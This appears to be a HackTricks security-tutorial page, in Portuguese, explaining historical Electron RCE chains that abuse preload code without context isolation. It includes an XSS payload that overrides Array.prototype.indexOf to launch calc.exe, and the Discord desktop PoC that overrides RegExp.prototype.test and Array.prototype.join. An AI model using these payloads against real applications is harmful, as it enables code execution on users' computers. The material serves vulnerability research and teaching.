# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>RCE no Electron via contextIsolation por meio de código preload

{{#include ../../banners/hacktricks-training.md}}

Estas são **cadeias históricas** nas quais o código preload compartilhava intrínsecos do JavaScript ou APIs privilegiadas com conteúdo do renderer controlado por um atacante. Com o isolamento de contexto ativado, o preload e a página normalmente têm realms JavaScript separados, portanto, substituições de protótipos na página não afetam automaticamente os objetos do preload. Valide a cadeia na versão exata do Electron/aplicativo e na implementação da ponte.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Exemplo 1

Exemplo de [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Este código abre links http(s) com o navegador padrão:

![RCE no Electron via isolamento de contexto por meio de código de preload - Exemplo 1: Este código abre links http(s) com o navegador padrão](<../../images/image (768).png>)

No aplicativo histórico afetado, uma navegação para um arquivo local, como `file:///C:/Windows/System32/calc.exe`, poderia alcançar um caminho de inicialização do sistema operacional; a intenção era que `SAFE_PROTOCOLS.indexOf` impedisse isso.

Portanto, um atacante poderia injetar este código JS por meio de XSS ou navegação arbitrária para uma página:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Como a chamada a `SAFE_PROTOCOLS.indexOf` sempre retorna 1337, o atacante pode contornar a proteção e executar a calculadora. Exploração final:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Consulte os slides originais para ver outras formas de executar programas sem que apareça um aviso solicitando permissões.<sup>[[1]](#references)</sup>

A cadeia histórica do Discord também considerava o carregamento de `file://127.0.0.1/electron/rce.jar` no estilo UNC como outro possível caminho de execução; valide a possibilidade de acesso na versão exata do Windows/Electron.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Exemplo 2: RCE no aplicativo Discord

Exemplo de [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Ao verificar os scripts preload, descobri que o Discord expõe a função, que permite chamar alguns módulos autorizados por meio de `DiscordNative.nativeModules.requireModule('MODULE-NAME')`, para a página web.\
Aqui, não pude usar módulos que permitem RCE diretamente, como o módulo _child_process_ , mas **encontrei um trecho de código que permite obter RCE substituindo os métodos internos do JavaScript** e interferindo na execução do módulo exposto.

A seguir está a PoC. Consegui confirmar que o aplicativo **calc** é **aberto** quando ch**amo a função `getGPUDriverVersions`** , definida no módulo chamado "_discord_utils_" no DevTools, ao **substituir `RegExp.prototype.test` e `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

A função `getGPUDriverVersions` tenta executar o programa usando a biblioteca "_execa_", como a seguir:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Normalmente, _execa_ tenta executar "_nvidia-smi.exe_", especificado na variável `nvidiaSmiPath`, mas, devido à substituição de `RegExp.prototype.test` e `Array.prototype.join`, **o argumento é substituído por "**_**calc**_**" no _execa**_**, durante o processamento interno**.

Especificamente, o argumento é substituído ao influenciar os caminhos de resolução de comandos e de processamento de argumentos no parser histórico `cross-spawn`.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Electron: Abusando da falta de isolamento de contexto - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [RCE no aplicativo Discord para desktop](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — Isolamento de contexto](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [revisão do analisador `node-cross-spawn` e caminhos exatos usados pela cadeia (linhas 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
